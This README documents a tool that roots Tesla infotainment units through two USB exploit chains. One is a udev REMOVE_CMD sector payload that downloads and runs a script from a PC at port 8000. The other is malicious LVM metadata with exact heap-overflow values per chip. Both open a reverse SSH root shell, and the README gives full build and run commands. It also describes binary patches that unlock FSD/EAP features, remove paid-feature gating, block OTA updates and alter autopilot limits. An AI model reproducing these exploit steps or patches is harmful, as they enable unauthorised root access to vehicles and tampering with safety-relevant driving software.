<div align="center">

# Tesla Root SSH

**特斯拉车机一键 Root + SSH 通道 —— Windows / macOS 双平台**

利用车机 udev 的 `REMOVE_CMD` 触发链：特制 U 盘 → 拔盘触发 → 车机从本机 `HTTP:8000` 下载并执行脚本 → 建立反向 SSH 隧道 → 本机拿到 root shell。
**2026.26.300.12 车机**走另一条 LVM 触发链（`B_66030` 恶意 PV 元数据 → LBA0 加载器 → LBA 131072 代理：SSH 反连或免网络的扇区邮箱），同样建立反向 SSH 隧道；两条链并行、互斥，界面里各自一个按钮。

Windows 版（C# / .NET 10 WinForms）与 macOS 版（SwiftUI）功能与中文文案 1:1 对应，**卡密 / 联网激活已完全移除**。

</div>

## 来源与版本

本仓库 fork 自 [SZK01010101010101/tesla-rootssh](https://github.com/SZK01010101010101/tesla-rootssh)。源码基线是上游 [v1.1.14](https://github.com/SZK01010101010101/tesla-rootssh/releases/tag/v1.1.14)（`4055882`）。上游发布页提供该版本的变更记录。本 fork 已发布 `v1.1.14`，该标签对应 fork 提交 `4309a4b`。客户端显示的版本号仍对应上游源码基线。

[PlaidBox](https://github.com/zwthys-cyber/PlaidBox) 是另一个项目，提供车机应用商店。[PlaidBox-Apps](https://github.com/zwthys-cyber/PlaidBox-Apps) 提供应用源码。PlaidBox 文档要求获准的车机访问权限，该权限由特斯拉的研究者授权流程决定。

仓库未附项目许可证。公开源码不代表已取得修改或再分发的许可，分发前请核实上游和所包含第三方材料的授权。

---

## 目录

- [来源与版本](#来源与版本)
- [它做什么](#它做什么)
- [原理](#原理)
- [双平台对照](#双平台对照)
- [仓库结构](#仓库结构)
- [快速开始](#快速开始)
- [六个页面](#六个页面)
- [从源码构建](#从源码构建)
- [兼容性与测试](#兼容性与测试)
- [300.12 LVM 触发链实现细节](#30012-lvm-触发链实现细节)
- [密钥](#密钥)
- [结束使用与恢复](#结束使用与恢复)
- [实现细节与已知坑](#实现细节与已知坑)
- [常见问题](#常见问题)
- [免责声明](#免责声明)

---

## 它做什么

车机固件里有一段 udev 规则，会读取 U 盘末尾扇区的内容，把其中的 `E:xxx=yyy` 解析成环境变量，并在拔盘时以 root 执行 `REMOVE_CMD`。本项目就是这条链路的完整实现：

1. 往 U 盘**末尾第 N-2 扇区**写 512 字节（不动其他数据，U 盘里的文件照常保留）
2. U 盘插到车机 USB 口，等 3~5 秒拔出
3. 车机以 root 执行 `curl http://<PC_IP>:8000/fixip.sh | sh`
4. `fixip.sh` 装好一个独立 sshd（:2222）和一个 `revwatch.sh` 守护进程
5. `revwatch.sh` 用 `ssh -R` 把车机 `127.0.0.1:2222` 反向映射到电脑的 `127.0.0.1:2200`
6. 电脑 `ssh -i "$HOME/Library/Application Support/TeslaRootSSH/ssh/id_tesla" -p 2200 root@127.0.0.1` → 车机 root shell

隧道建立后，图形界面提供**配置开关表**（读车机 `ldvs` 配置、改值、回读校验）、**自定义命令**、**文件管理**（浏览 / 编辑 / 上传 / 下载，保存前自动 `.bak`）、**AI 帮改**（在本地按关键词匹配配置候选，可手动测试 OpenAI 兼容 API）、**车机补丁**（哨兵回放 / 库补丁组 / SR 显示增强）。

---

## 原理

```
        PC (Windows / macOS)                        Tesla 车机 (Linux)
 ─────────────────────────────                 ──────────────────────────────
  agent_server.py   :8000   ────── HTTP ──────▶  curl 拉 fixip.sh / a.sh
                                                 fixip.sh: 装 sshd:2222 + revwatch

  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  revwatch: ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
                                                 (车机用自己的 sshd 监听 2222)

  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **车机 → PC:2222**：用户固定为 `rev`，用 `id_rev` 私钥认证；服务端只放行转发到 `127.0.0.1/localhost/::1` 的 `{2200, 2201}` 端口
- **PC → `root@127.0.0.1:2200`**：用本机生成的 `id_tesla` 私钥，得到车机 root shell
- **密钥不在仓库里**：`id_tesla` / `id_rev` / `host_rev_key` 在本机首次运行时由 `sshkey.py` 用 `ssh-keygen` 生成，放在 app 私有目录（mac: `~/Library/Application Support/TeslaRootSSH/ssh/`，win: `%APPDATA%\TeslaRootSSH\ssh\`）。运行期生成的文件（日志 / `fixip.sh` / `job.txt` / `remote/`）也在这层私有目录的 `run/` 下，**不写进 App 包**（写进包会破坏签名封条 → TCC 授权失效）。生成脚本可能包含反向隧道私钥，详见[密钥](#密钥)。
- **U 盘载荷格式**：`"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=<命令>\n`，补零到 512 字节；写入 LBA = `总扇区数 - 2`
- **触发命令**：`/bin/sh -c 'for H in <PC_IP>; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'`

`/home` 分区重启后保留，所以**落地过一次之后，后续重连不再需要写盘** —— 直接点「只启动 SSH 通道」即可。

### 先选路：200.11 及以下 → REMOVE_CMD 盘；300.12 → LVM 触发盘

同一支 U 盘**只能二选一**：`blkid` 对整盘只给一个 `ID_FS_TYPE`。200.11 链要 `isw_raid_member`（末扇区 `Intel Raid ISM Cfg Sig.`），300.12 链要 `LVM2_member`（LBA0 的 `LABELONE`）——`idinfos[]` 里 isw 探针排在 lvm2 前面，同时命中就整盘判成 `isw_raid_member`，`69-dm-lvm.rules` 的 `ENV{ID_FS_TYPE}!="LVM2_member", GOTO="lvm_end"` 直接把 pvscan 挡掉。所以：

| 车机固件 | 用哪个盘 | 写盘方式 |
|---|---|---|
| 2026.26.200.11 及以下（`uname -a` 里的 hostname 是 `infoz`，AMD 车机） | 「2. 200.11 及以下车机 · REMOVE_CMD 盘」+「一键制作 U 盘并启动 SSH」 | **只写末扇区**（LBA 总扇区数 − 2），不清空 U 盘里的文件 |
| 2026.26.300.12（`uname -a` 的 hostname 是 `ice`、内核 `5.4.302-PLK`，Atom / AMD 都有） | 「2b. 300.12 车机 · LVM 触发盘」 | **整盘写 128 MiB**，会清空该 U 盘（专用盘） |

固件判据（车机端）：`cat /usr/lib/udev/rules.d/50-udev-default.rules | wc -l` → **117 行含 `REMOVE_CMD` hook = 200.11 及以下，115 行 = 300.12**（300.12 删了 `ACTION=="remove", ENV{REMOVE_CMD}!="", RUN+="$env{REMOVE_CMD}"` 那条）。`uname -a` 主机名：`infoz` = AMD；`ice` + `Linux ice 5.4.302-PLK` + `Intel(R) Atom(TM) Processor A3950 @ 1.60GHz` = Atom（Intel MCU2）。

### 300.12 车机：LVM 触发链（AMD / Atom）

2026.26.300.12 上 `REMOVE_CMD` 这条路走不通了，改走 **LVM PV 元数据**（`B_66030`）触发：

```
        PC (Windows / macOS)                        Tesla 车机 300.12 (LVM)
 ─────────────────────────────                 ──────────────────────────────
  U 盘（整盘 128 MiB 镜像） ──── USB ─────────▶  udev → lvm pvscan 读 LBA0 的恶意 PV 元数据
                                                  → 执行 LBA0 的 /bin/sh 加载器
                                                  → dd skip=131072 count=16 | setsid /bin/sh
                                                  → LBA 131072 的 root 代理：
                                                     装 sshd:2222 + revwatch（id_rev 反连 PC:2222）
                                                     + 从 HTTP:8000 拉 fixip.sh
  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **镜像布局**（128 MiB / 262144 × 512B）：LBA 0..20 = `B_66030_blob.bin`（LBA0 加载器 + LVM2 元数据），LBA 131072..131084 = `ssh_agent.sh`（≤ 8192 字节，`REV_HOSTS`/`REV_PORT` 由生成器替换），其余全零
- **`REV_HOSTS` 写死在镜像里**：生成镜像时把当前选中的网卡 IP 填进去，换 Wi-Fi / 换 IP 要重做整盘
- **整盘写入会清空 U 盘**（≥ 128 MiB 的专用盘），和 `REMOVE_CMD` 的「只写末 512 字节」不同 —— 界面里是另一个按钮，写前会弹确认
- 车机侧装的东西和 200.x 完全一致：`sshd :2222`（`id_tesla` 公钥）+ `revwatch`（`id_rev` 反连）+ `curl` 拉 `/home/tesla/fixip.sh`，所以隧道建立后的配置/命令/文件/AI/补丁各页照常用
- 产物：`mac/lvm/B_66030_blob.bin`（sha256 `2c04da17…`）+ `mac/lvm/ssh_agent.sh`（模板，含 cgroup 迁移块 + fixip 拉取块）+ `mac/lvm/sector_agent.sh`（扇区邮箱脚本，1777 B）

#### 300.12 的两种盘面：SSH 反连 vs 扇区邮箱

LBA 0..20 的 blob 一样，**只有 LBA 131072 的代理不同**（`--agent ssh|sector`，界面 2b 区「代理」下拉）：

| `--agent` | LBA 131072 | 通知机制 | 需要电脑起服务 | 用途 |
|---|---|---|---|---|
| `ssh`（默认） | `ssh_agent.sh`（≤ 8192 B） | 装 `sshd:2222` + `revwatch` 反连 `PC:2222` | 要（HTTP 8000 + 反向 SSH 2222） | 拿到 root shell，之后配置/命令/文件/AI/补丁全套 |
| `sector` | `sector_agent.sh`（1777 B） | **扇区邮箱**：每 1 秒读 LBA 131200 的 `<id>\n<命令>` 执行，输出写 LBA 131264（32 扇区 / 16 KiB），状态写 LBA 131328 | **不要**（不联网、不装东西） | 真车验证 / 只读命令 / 预埋命令带结果回读 |
| `sector` + `--trigger` | 同上，LBA 131200 预埋「拉 fixip.sh 的 curl 循环」 | 同上 | 要（拉 fixip.sh 后走 ssh 链） | 无网探测确认后直接落地 |

扇区邮箱的常量（`lvm_usb.py`）：`CMD_LBA=131200`、`OUT_LBA=131264`（`OUT_SECTORS=32`）、`STAT_LBA=131328`、`RAN_MARK_LBA=131329`（`L`）、调试标志 `131400/131408/131416/131424/131432/131440/131448`（`X A 1 2 3 4 5`）。

**Atom + `--agent sector` + 默认命令 `id; uname -a` 的镜像就是交接包真车验证过的那个盘**：sha256 `f699e1e53feee2485cab3c51e29decd8df52e02e3d9abf17a56ded08a7ae0355`（`tests/test_lvm_chip.py::TestSectorMailbox` 逐字节锁住）。真车环境：`Linux ice 5.4.302-PLK`、`Intel(R) Atom(TM) Processor A3950 @ 1.60GHz`、glibc 2.41、中国区 `2026.26.300.12`，输出区回写 `uid=0(root)`。**纯 U 盘，不需要 ESP32。**

扇区邮箱模式的判读（`--inspect` / 界面「LVM 盘检查」）：`agent_mode=sector`、`ran`（131329 首字节 `0x4C`）、`cmd`（131200 的预埋命令）、`status`（131328，`<id> <rc>`）、`out`（131264 的输出）、`flags`（7 个调试标志）、`root_confirmed`（输出区含 `uid=0(root)`）。改命令要换 id（agent 内存里记着上次的 `last`）：`lvm_usb.py --send-cmd "id" /dev/diskN`（自动取旧 id + 1）。

#### 两套芯片：AMD（Ryzen）与 Atom（Intel MCU2）

300.12 的 `lvm2` 是同一个 2.03.31，但 AMD 与 Atom（Intel MCU2）的 rootfs 是**两份不同编译产物**，`cmd_context` 的堆偏移不重合。恶意 PV 元数据里 `testlv` 的 `stripes` 数组有 4 个特殊 extent 值就是「受控数据」（越界写进 `cmd_context` 一带）：

| 槽位 | AMD（`B_66030`） | Atom（Intel MCU2，**真车验证**） |
|---|---|---|
| pe49 | 417287 = 0x65e07 | **433687 = 0x69e17**（= 0x69c77 + 0x1a0） |
| pe55 | 268362996 | 268362996 |
| pe59 | 268132868 | 268132868 |
| pe61 | 266562673 | **266586921 = 0xfe3cb29** |

`cmd->filter` 偏移 F = `pe49 + 0x229`：AMD = **0x66030**（417287 + 0x229），Atom = **0x6a040**（433687 + 0x229）。早期笔记/静态分析报告里写的「F − 0x230」是笔误（0x66030 − 0x230 = 0x65e00 ≠ 0x65e07），真车验证的是 +0x229。Atom 的 pe61 比 AMD 大 24248（不是 16 的倍数），**是独立自由度**——不能用 AMD 调出来的 (F, A/B shift) 两轴模型外推 Atom。`pe55 / pe59` 与 AMD 相同。Atom blob sha256 `5ea143f9…`，由 `retune_blob` 在 AMD 原厂 blob 上原地改 4 个数 + 重算两处 CRC 得到。

界面 2b 区有「车机芯片」下拉（AMD / Atom）与「代理」下拉（SSH 反连 / 扇区邮箱 / 扇区邮箱 + 触发命令），`lvm_usb.py --build --chip atom` 会在 AMD 原厂 blob 上**原地改这 4 个数字并重算 LVM2 的两处 CRC**（`mda_header` 自身 + `raw_locn[0]`），不另存 blob 文件；AMD 原厂 blob 一字节不动。选错芯片的表现是：`pvscan` 读完元数据就退出（不执行 LBA0 加载器），车机没有任何反应也不报错。`--inspect` 会按 blob 的 sha256 回显识别出的芯片（`chip: amd|atom`）。

---

## 双平台对照

| 方面 | Windows 版 | macOS 版 |
|---|---|---|
| 界面 | C# / .NET 10 WinForms | SwiftUI（单文件 `main.swift`） |
| 后端 | 内嵌 Windows Python 3.13（`scripts/runtime/`）+ asyncssh | 系统 `/usr/bin/python3` + `_vendor/asyncssh` |
| 造盘 | `\\.\PhysicalDriveN` + WMI 枚举 | `/dev/rdiskN` + `diskutil` |
| 提权 | `app.manifest` asInvoker，写盘时提示右键「以管理员身份运行」（UAC） | `sudo` 运行写盘命令 |
| 防火墙 | `netsh advfirewall` | 首次监听系统弹窗「允许来电连接」 |
| 业务脚本 | `agent_server.py` / `rev_ssh_server.py` / `fixip.template.sh` / `a.sh` / 密钥 —— **与原版逐字节一致** | 同上，同一份文件 |
| 卡密验证 | 原版 `trs-activate.pages.dev` + 绑机 —— **已移除** | 同，已移除 |
| 启动页调试 | 环境变量 `TRS_PAGE=1..6` | 环境变量 `ROOTSSH_PAGE=home/config/cmd/files/ai/mcu` |
| 崩溃日志 | `%APPDATA%\TeslaRootSSH\crash.log` | `~/Library/Application Support/TeslaRootSSH/` |

`car_config.py` 是唯一有平台差异的业务脚本：Windows 分支把备份写到 `%APPDATA%\TeslaRootSSH\backups` 并强制 stdout 为 UTF-8（见[已知坑](#实现细节与已知坑)）。

---

## 仓库结构

```
tesla-rootssh/
├── win/                      Windows 版（.NET 10 WinForms）
│   ├── *.cs                  界面 + 业务（Page*.cs 对应六个页签）
│   ├── TeslaRootSSH.csproj
│   ├── app.manifest
│   ├── catalog.tsv           车机配置项候选表（320 项）
│   └── scripts/              Python 后端（内嵌 runtime/ 不进仓库）
│       ├── agent_server.py   HTTP :8000
│       ├── rev_ssh_server.py 反向 SSH :2222
│       ├── car_config.py     配置读写 / dump / export
│       ├── fixip.template.sh 车机脚本模板
│       └── sshkey.py         本机密钥生成（id_tesla / id_rev / host_rev_key）
│       └── a.sh              车机常驻 agent（可选）
├── mac/                      macOS 版（SwiftUI）
│   ├── app/RootSSH/main.swift
│   ├── app/RootSSH/Info.plist
│   ├── build.sh              一键编译 + 打包 + ad-hoc 签名
│   ├── run.sh                启动 / 停止 8000 + 2222
│   ├── make_usb.py           造盘（写盘 / 生成镜像 / 检查 / 恢复）
│   ├── usbdisk.py            纯 Python 造 MBR + FAT32 镜像
│   ├── lvm_usb.py            300.12 LVM 触发盘（--build / --inspect / --device）
│   ├── lvm/
│   │   ├── B_66030_blob.bin  恶意 PV 元数据 + LBA0 加载器（10752 B）
│   │   ├── ssh_agent.sh      LBA 131072 root 代理模板（__ REV_HOSTS / REV_PORT）
│   │   └── sector_agent.sh   LBA 131072 扇区邮箱代理（1777 B，= esp32 sketch 里的 AGENT_SCRIPT）
│   ├── netinfo.py            探测本机私有 IP / MAC
│   ├── make_fixip.py         用本机 IP 填 fixip.template.sh
│   ├── connect.sh            连车机 root shell
│   └── sshkey.py             本机密钥生成（密钥不入库，见下「密钥」）
├── tests/                   Python 回归测试
├── docs/
│   └── 安卓移植可行性.md       Android 端移植可行性调研（含 libaums / MINA SSHD 源码核对）
├── esp32/                    ESP32-S3 无线 U 盘 gadget（诊断 + 免插盘，见 esp32/README.md）
│   └── lvm_gadget/
│       ├── lvm_gadget.ino    Arduino sketch（USB MSC + Wi-Fi AP + HTTP 遥测）
│       ├── usb_blob_amd.h    AMD blob 头（lvm_usb.py --emit-esp32-headers 生成）
│       └── usb_blob_atom.h   Atom blob 头（同上）
└── assets/
```

---

## 快速开始

### Windows

1. 下载 Release 里的 `TeslaRootSSH-win-x64.zip`，解压到任意目录（**不要只拷 exe，要整个目录**，`scripts/` 必须一起在）
2. 右键 `TeslaRootSSH.exe` →「以管理员身份运行」（写 U 盘需要）
3. ①页选好网卡（显示 PC 的 IP / MAC）→ 选好 U 盘 → 点「一键制作 U 盘并启动 SSH」（200.x 及以下固件）
   **300.12 固件**：选好 U 盘 → 点 2b 区的「制作 300.12 LVM 触发盘（整盘写）」（会清空该 U 盘）
4. 把 U 盘插到车机 USB 口，等 3~5 秒（300.12 等 5~10 秒）拔出（扇区邮箱盘：插 10 秒后拔回电脑，点「LVM 盘检查」看输出区）
5. 状态栏出现「车机隧道 2200：已连通」后，点「进入 Root SSH」

### macOS

```sh
# 1) 启动服务（会先生成 fixip.sh，再起 8000 / 2222）
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./run.sh

# 2) 制作并写入 U 盘（会清空该盘！先 diskutil list 确认）
#    多网卡时建议用 --ips 只指定「车机同网段的那台 PC 的 IP」
sudo .venv/bin/python make_usb.py --device /dev/rdiskN --yes --ips "192.168.x.y"

# 3) U 盘插车机 USB 口，等 3~5 秒拔出，隧道自动建立

# 4) 连接 root shell
./connect.sh

# 停止
./run.sh stop
```

也可以直接下载 Release 里的 `Tesla-Root-SSH.dmg`，拖进「应用程序」后打开（已 ad-hoc 签名，首次打开需在「系统设置 → 隐私与安全性」点「仍要打开」）。

只生成镜像不写盘，先看效果：

```sh
.venv/bin/python make_usb.py --image tesla_trigger.img --size-mb 64
.venv/bin/python make_usb.py --hex          # 只看 512 字节载荷扇区

# 300.12：只生成 128 MiB LVM 镜像（写到 ~/Library/Application Support/TeslaRootSSH/lvm_B_66030_usb.img）
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y"
# Atom（Intel MCU2）车机：加 --chip atom（只换元数据 pe 调参，其余一样）
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y" --chip atom
# 整盘写入 U 盘（会清空；需 root；--yes 确认）
sudo .venv/bin/python lvm_usb.py --device /dev/rdiskN --ips "192.168.x.y" --yes
# 300.12 扇区邮箱盘（免网络；Atom + 默认命令 == 交接包真车验证镜像 f699e1e5…）
.venv/bin/python lvm_usb.py --build --chip atom --agent sector --out atom_mailbox.img
# 邮箱盘上再预埋一条命令（id 自动 +1；改命令必须换 id）→ 插车 10 秒 → 拔回来看
sudo .venv/bin/python lvm_usb.py --send-cmd "id; uname -a" /dev/rdiskN
# 只读检查该盘是不是 300.12 LVM 触发盘（blob / 代理类型 / REV_HOSTS / chip / 邮箱输出区）
.venv/bin/python lvm_usb.py --inspect /dev/diskN
```

---

## 六个页面

| 页签 | 作用 |
|---|---|
| **① U 盘 / SSH 通道** | 选网卡（读 IP / MAC）、选 U 盘（显示目标 LBA）、一键制作、只启动 SSH、进入 Root SSH、扇区检查、恢复 U 盘原扇区、实时状态与日志；**2b 区**：300.12 LVM 触发盘（整盘 128 MiB、会清空 U 盘）+ LVM 盘检查 |
| **② 车机配置开关** | 隧道连通时用 `car_config.py --dump` 读车机真实当前值，否则回落到 `catalog.tsv`；勾选改值后写入并**回读校验**，支持「还原初始」「导出 CSV」 |
| **③ 自定义命令** | 单行 Linux 命令通过 SSH 在车机执行，输出/报错实时显示，支持历史（↑↓）、停止、清屏 |
| **④ 文件管理** | `ls -la` 浏览、编辑保存（自动生成 `.bak`）、还原 `.bak`、上传 / 下载（scp 走 :2200） |
| **⑤ AI 帮改** | 填你自己的 OpenAI 兼容中转地址 / Key / 模型；候选匹配在本地完成。API 配置用于手动测试连接，详见[常见问题](#常见问题) |
| **⑥ 车机补丁** | 都是「改车机自带二进制 / 库 → bind-mount 覆盖 → 重启服务」，不改 `/usr` 原件，车机重启后失效需重跑。**A 哨兵回放**：按**符号名**定位 `QtCarServer` 的 `hasMobileDashcamViewer / mobileDashcamViewerEnabled / hasWebcamFeature`（不再写死偏移）+ `libQtCarGUI` 三处（CN 跳转改 jmp、入口恒 true、`WebcamSwitch::updateSwitch` 去 premium 门控），建远程录像标志文件，并做**实时哨兵**（`hermes-livestream` 去 factory 门控 + `GUI_mobileCameraAccessEnabled=true`）；另有独立按钮**能力全放开**（参考 ZZctines/tesla-infoz-webcam-unlock）：对 `QtCarServer / libQtCarGUI / libQtCarVAPI` 三库按符号名把 10 个 `VehicleUtils` 摄像头能力函数（Capabilities / Feature / MobileDashcam / Summon / Selfie / SentryPreviews / CabinCamera / Photobooth）入口打成 `b001c39090` 恒 true + GUI 的 `WebCamSettings::isAvailable`，另建 `remote_photobooth_enabled`；**不闪灯**（独立按钮）：按符号名定位 `WebcamCommandHandler::headlightTimerTick()`，入口 3 字节换 `31 c0 c3`（`xor eax,eax; ret`，原厂 `41 57 41` 整段替换才栈平衡）—— 这个 tick 在摄像头会话激活期间把 `GUI_headLightFlashRequest` 写成 1，短路后开实时摄像头大灯不再闪；视频 / 音频 / WebRTC 与接近灯、回家照明、远光、转向灯全不动，跟 A 区共用 `/tmp/QtCarServer.patched` 副本，A 区重跑时会自动补回这 3 字节；**B 库补丁组**：`vent`（副驾出风 / 欢迎动画）、`theater`（剧场 / 全挡视频 / 挡内全屏 / Boombox）、`drivemodes`（加速模式 / 牵引力 / TLSSC / 自动换挡：GUI+VAPI 门控并写 `FEATURE_autoshiftDREnabled=true`，回滚恢复原值 / AP 限速 / USS 十区）、`otahide`（关闭 OTA / 屏蔽更新弹窗）、`summon`（智能召唤 10000m / 配置变化不重启）、`fsd`（FSD 控制权 / 全能力放开 24 处）、`noelon`（17 个服务桩 + odin 远程执行面封堵）；**C SR 显示增强**：`libApVizGodot` 18 处 dd 补丁 + 注入 lane_smooth 代码页 + `ap_visualization.zip` shader / 配色改写；**D EAP 无模块**（sdv 开关法）：AMD 300.12 精确哈希走独立 `libQtCarUtils` 适配；其它构建必须先确认 `summon` 配置变化不自动重启补丁已挂载，再写 `VAPI_autopilot=Enhanced(2)` + 一组 EAP `FEATURE_*` 开关。keepalive 在 VAPI 首次写入被回落后停止重写，避免重复触发配置重启；`/home/tesla/fixip.sh` 开机自启，不碰证书 / FSD 专属开关；**E 车机重启后一键恢复**：每次启用都记进 `/home/tesla/.trs_state.json`（`/home` 重启保留），重启后照单重放 |


`catalog.tsv` 格式：`键名 \t 类型 \t 模块 \t 中文说明 \t 默认值 \t ...`（320 项，可自行扩充）。

---

## 从源码构建

### Windows

Windows 客户端使用 .NET SDK 10，项目文件在 `win/TeslaRootSSH.csproj`。下方示例以 `win/` 为当前目录，目标为 Windows x64。

```powershell
dotnet publish -c Release -r win-x64 -p:EnableWindowsTargeting=true
# 产物：bin\Release\net10.0-windows\win-x64\publish\
```

`scripts/runtime/`（内嵌 Python 3.13 + asyncssh）不进版本库，需自行准备：把便携版 Python 放进 `scripts/runtime/`，保证 `runtime/python.exe` 存在。没有内嵌 runtime 时会回落到系统 `python`。

### macOS

需要 Xcode Command Line Tools（`swiftc` + `xcrun`）和 Python 3。

```sh
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./build.sh          # 编译 SwiftUI → 拷脚本 → 装 _vendor → Info.plist + 图标 → ad-hoc 签名
open app/RootSSH.app
```

`mac/build.sh` 的部署目标为 macOS 13.0，分别编译 Apple Silicon（`arm64`）与 Intel（`x86_64`）组件。部署目标是构建配置，实际通过验证的系统版本见下节。

## 兼容性与测试

| 范围 | 当前证据 |
| --- | --- |
| Windows 客户端 | 项目配置为 .NET 10、Windows x64。仓库未列出实测的 Windows 版本。 |
| macOS 客户端 | 构建配置为 macOS 13.0、Apple Silicon 和 Intel。仓库未列出实测的 macOS 版本。 |
| 车机固件 | 上游记录涉及 `2026.26.200.11` 和 `2026.26.300.12`，不同芯片及功能的验证范围见对应章节。其它固件组合的兼容性未在本 fork 确认。 |

仓库的 [`tests/`](tests/) 包含 Python 回归测试，覆盖部分配置、补丁和平台相关逻辑。测试源码的存在不代表客户端构建、外围设备或真车验收已经通过。本次文档更新没有新增实测结论。

---

## 300.12 LVM 触发链实现细节

**镜像由 `lvm_usb.py --build` 生成，blob 与代理分两段写入。** `lvm/B_66030_blob.bin`（10752 B，sha256 `2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c`）是原 kit 的 `B_66030_agent.img.gz` 前 10752 字节（LBA 0 的 `/bin/sh` 加载器 + LVM2 元数据，后面全是 0）；`lvm/ssh_agent.sh` 是 LBA 131072 的 root 代理模板，生成时把 `REV_HOSTS="..."` / `REV_PORT="..."` 替换成当前网卡 IP。代理**受 8192 字节硬上限**（加载器只 `dd skip=131072 count=16`），`render_agent()` 超长时从 `REV_HOSTS` 尾部逐个丢 IP 直到塞得下（模板本身 7022 B，留给 hosts 约 1170 B，约 55 个 IPv4）。

**Atom 芯片的 blob 是运行时算的**（`retune_blob`）：从 AMD 原厂 blob 复制一份，把 VG 元数据文本里 `stripes` 数组下标 49/55/59/61 的十进制 extent 换成 `PE_ATOM`（位数必须与原值相同，原地替换），再重算 `mda_header` 的两处 CRC（`raw_locn[0].crc` 是文本的 crc、`mda_header.crc` 是 header 前 4 字节之外 508 字节的 crc，算法都是 LVM2 的 `crc32(初值 0xf597a6cf 且终值取反)`，等价于 `zlib.crc32(data, 0xf597a6cf ^ 0xffffffff) ^ 0xffffffff`）。Atom blob 的 sha256 是 `5ea143f9b3ea60c5cdd25c66beaa4e2100bbf46bb337037cbd25649452775e2e`。`retune_blob` 拒绝非 AMD 原厂值的基线（防止对已调参的 blob 二次调参）和位数不同的新值。

**代理脚本对原 kit 的两处改动**（都是 200.x 版本已验证过的坑）：
1. **cgroup 迁移块**：LVM pvscan 由 udev 拉起，代理及其所有子进程（sshd / revwatch）会继承 udev 的 200 MiB 内存 cgroup（200.11 上实测 oom_kill 几十次、隧道随机掉线）。代理开头加 `echo $$ > /sys/fs/cgroup/memory/apps/cgroup.procs`，子进程随之进入 1000 MiB 的 apps。
2. **拉 `/home/tesla/fixip.sh`**：代理末尾用 `curl`（兜底 `wget`）从 `REV_HOSTS` 拉 `http://<PC>:8000/fixip.sh` 存到 `/home/tesla/fixip.sh`；仅当车机自带 `/var/etc/ssh/ssh_host_ed25519_key`（固件主机密钥）存在时才 `sh fixip.sh`（否则它的 `sshd_tesla.conf` 会覆盖代理自建的 fallback 主机密钥配置）。`eap_mod.py` 的 EAP 开机自启钩子改的就是这个文件（`fixip.sh` 里 `revwatch.sh` 检测到 `/tmp/revwatch.pid` 已活会立即退出，不冲突）。

**revwatch 的 `@HOSTS@` / `@PORT@` 用 `sed -i.bak -e` 替换**：原 kit 是 `sed -i -e`，GNU sed 没问题，但 BSD/macOS 的 `sed -i` 会把 `-e` 当备份后缀、占位符原样留在文件里（`HOSTS="@HOSTS@"` 卡死等）。`-i.bak` + `rm -f *.bak` 双平台通用（车机 busybox sed 也支持 `-i.bak`）。

**整盘写与 `--inspect` 判断**：整盘 128 MiB 分 4 MiB 块顺序写（部分 USB 桥一次写整盘会短写），写完关句柄重新打开回读校验「LBA 0..20 blob + LBA 131072 起代理」两块；`--inspect` 读同样两块判 `is_lvm_boot`（sha256 比对）与 `has_agent`，并解出当前镜像里的 `REV_HOSTS`。车机加载器每次启动会 `printf L | dd of=$D bs=512 seek=131329`，所以**写完盘后 LBA 131329 那 1 字节是「是否已被车机跑过」的标记**（`0x4C`，`--inspect` 的 `ran` 字段与 `LvmDisk.Inspect` 都会报）。

**车机没反应的诊断：`esp32/` 里有一块 ESP32-S3 的无线 gadget**（USB 大容量存储 + Wi-Fi AP + HTTP 遥测）。它用同一份 blob 在 RAM 里造 128 MiB 虚拟盘，能区分「`pvscan` 根本没读（枚举/udev 问题）」和「读了 MDA 但越界写没命中（pe 调参问题）」，见 [esp32/README.md](esp32/README.md)。两份 blob 头（`usb_blob_amd.h` / `usb_blob_atom.h`）由 `lvm_usb.py --emit-esp32-headers` 生成，sketch 顶部 `#define G_CHIP_ATOM 1` 切芯片；遥测里的 `ran` 就是上面那个 LBA 131329 的 `'L'`。

**U 盘容量**：镜像按 128 MiB 构造（262144×512 B），但实测在 3.75 GB 普通 U 盘上照样触发（车机枚举到的设备名可能是 `/dev/sdb`，代理里 `D="${D:-/dev/sda}"; [ -b "$D" ] || D=/dev/sda` 已兼容回退）。小于 128 MiB 的盘直接拒写。

**车机会拦入站 2222**（实测电脑主动连车机 2222 超时），所以 300.12 也必须走**反向隧道**——`REV_HOSTS` 必须填对 PC 的 IP；管理台/本程序连的始终是 `127.0.0.1:2200`。

---

### AMD 2026.26.300.12 的 EAP 适配

EAP 的 `VAPI_autopilot=Enhanced` 在 AMD 300.12 上会触发 `CarConfigChangeProcessRestarter`：QtCar 重启、配置回落 Basic，再写再重启。`eap_mod.py` 会按精确 SHA-256 识别本机 `libQtCarUtils.so.1.0.0`，把导出符号 `CarConfigChangeProcessRestarter::restartProcess()` 入口改成 `ret` 后 bind-mount；随后先停 QtCar/QtCarVehicle、写 EAP 配置、再启动 UI，避免 UI 读取旧配置。回滚会卸载该库补丁并恢复 xpin。

- AMD30012 原库 SHA-256：`0f23fb29509982e93ddf5154e62deef08fbb36fe612ca1d5972e29c869e6d849`
- 补丁后 SHA-256：`677d92e1b98523e7076478f5a71621f867171877a432b98a476e2fa6ad6d1fa1`
- 文件偏移：`0x47caa0`（符号 VMA `0x47daa0`），首字节 `41` 改为 `c3`
- 只对上述哈希生效；其他构建不写入 EAP DataValue，除非 `summon` 组“配置变化不自动重启”已匹配并挂载。
- A 区行车记录仪启用前会预检 `summon` 重启保护，并拒绝与 `noelon` 同时启用；QtCar 服务需在两次状态采样中保持同一 PID，否则自动回滚 A 区。
- `drivemodes` 除 GUI/VAPI 门控外会启用 `FEATURE_autoshiftDREnabled`，先备份原值并回读验证；回滚时恢复并验证原值。

## 密钥

